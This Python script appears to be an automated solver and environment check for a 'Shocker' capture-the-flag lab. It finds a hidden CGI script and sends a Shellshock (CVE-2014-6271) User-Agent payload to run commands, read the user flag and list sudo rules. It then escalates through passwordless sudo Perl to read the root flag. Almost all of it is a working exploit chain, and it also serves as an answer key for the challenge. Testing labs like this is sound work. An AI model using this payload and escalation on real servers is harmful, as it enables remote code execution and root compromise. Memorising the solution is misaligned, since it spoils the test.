#!/usr/bin/env python3
"""Independent HTTP player for each Shocker Challenge, always against a fresh target."""
import os
import socket
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("TARGET_URL", "http://shocker-target").rstrip("/")
CGI_SCRIPT = None
SCENARIO = os.environ.get("SCENARIO", "shocker")
VALID_SCENARIOS = {"uptime-monitor", "maintenance-audit", "shocker"}
if SCENARIO not in VALID_SCENARIOS:
    raise SystemExit(f"Unknown Shocker scenario: {SCENARIO}")

EXPECTED_USER_FLAG = os.environ.get("EXPECTED_USER_FLAG", "")
EXPECTED_ROOT_FLAG = os.environ.get("EXPECTED_ROOT_FLAG", "")
if SCENARIO in {"uptime-monitor", "shocker"} and not EXPECTED_USER_FLAG:
    raise SystemExit("Expected User Flag is required for this scenario")
if SCENARIO in {"maintenance-audit", "shocker"} and not EXPECTED_ROOT_FLAG:
    raise SystemExit("Expected Root Flag is required for this scenario")


def request(path, user_agent=None):
    req = urllib.request.Request(BASE + path)
    if user_agent:
        req.add_header("User-Agent", user_agent)
    try:
        with urllib.request.urlopen(req, timeout=12) as response:
            return response.status, response.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode("utf-8", errors="replace")


def shellshock(command):
    # Apache passes User-Agent to the genuine CGI process as HTTP_USER_AGENT.
    # Vulnerable Bash 4.3 parses the function-shaped value before user.sh runs.
    payload = "() { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; " + command
    return request(CGI_SCRIPT, payload)


host = urllib.parse.urlsplit(BASE).hostname
with socket.create_connection((host, 2222), timeout=5) as sock:
    banner = sock.recv(180)
    assert banner.startswith(b"SSH-2.0-"), f"Expected native OpenSSH 2222, got {banner[:80]!r}"

status, homepage = request("/")
assert status == 200 and "Don't Bug Me!" in homepage
assert "/cgi-bin/" not in homepage, "Do not reveal the discovery path in the landing page"
cgi_directory = None
for candidate in ("cgi-bin", "cgi", "scripts", "bin"):
    candidate_status, _ = request(f"/{candidate}/")
    if candidate_status == 403:
        cgi_directory = candidate
        break
assert cgi_directory == "cgi-bin", f"Could not discover the non-listable CGI directory: {cgi_directory!r}"

cgi_script = None
normal = ""
for candidate in ("uptime.sh", "status.sh", "user.sh"):
    candidate_path = f"/{cgi_directory}/{candidate}"
    candidate_status, candidate_body = request(candidate_path)
    if candidate_status == 200 and "Just an uptime test script" in candidate_body:
        cgi_script = candidate_path
        normal = candidate_body
        break
assert cgi_script == "/cgi-bin/user.sh", f"Could not discover the uptime CGI script: {cgi_script!r}"
CGI_SCRIPT = cgi_script
assert "uptime" in normal.lower() or "load average" in normal.lower()
print(f"PASS: HTTP candidate enumeration discovered {cgi_script}", flush=True)
print(f"PASS [{SCENARIO}]: ordinary site, unlinked native CGI and normal uptime behavior", flush=True)

status, identity = shellshock("/usr/bin/id")
assert status == 200 and "uid=1001(shelly)" in identity, identity[:800]
print("PASS: CVE-2014-6271 executes through Apache CGI as shelly UID 1001", flush=True)

if SCENARIO in {"uptime-monitor", "maintenance-audit", "shocker"}:
    status, user_flag = shellshock("/bin/cat /home/shelly/user.txt")
    assert status == 200 and EXPECTED_USER_FLAG in user_flag, user_flag[:800]
    print("PASS: exact per-instance User Flag recovered through Shellshock before any Root-stage check", flush=True)

if SCENARIO in {"maintenance-audit", "shocker"}:
    status, sudo_rules = shellshock("/usr/bin/sudo -n -l")
    assert status == 200 and "/usr/bin/perl" in sudo_rules and "NOPASSWD" in sudo_rules, sudo_rules[:800]
    print("PASS: actual sudoers rule permits passwordless Perl", flush=True)

    root_command = (
        "/usr/bin/sudo -n /usr/bin/perl -e "
        "'open(F, q{<}, q{/root/root.txt}) or die $!; print while <F>'"
    )
    status, root_flag = shellshock(root_command)
    assert status == 200 and EXPECTED_ROOT_FLAG in root_flag, root_flag[:1200]
    print("PASS: Shellshock -> native sudo Perl -> exact per-instance Root Flag", flush=True)

print(f"PASS: {SCENARIO} completed from a clean target instance", flush=True)
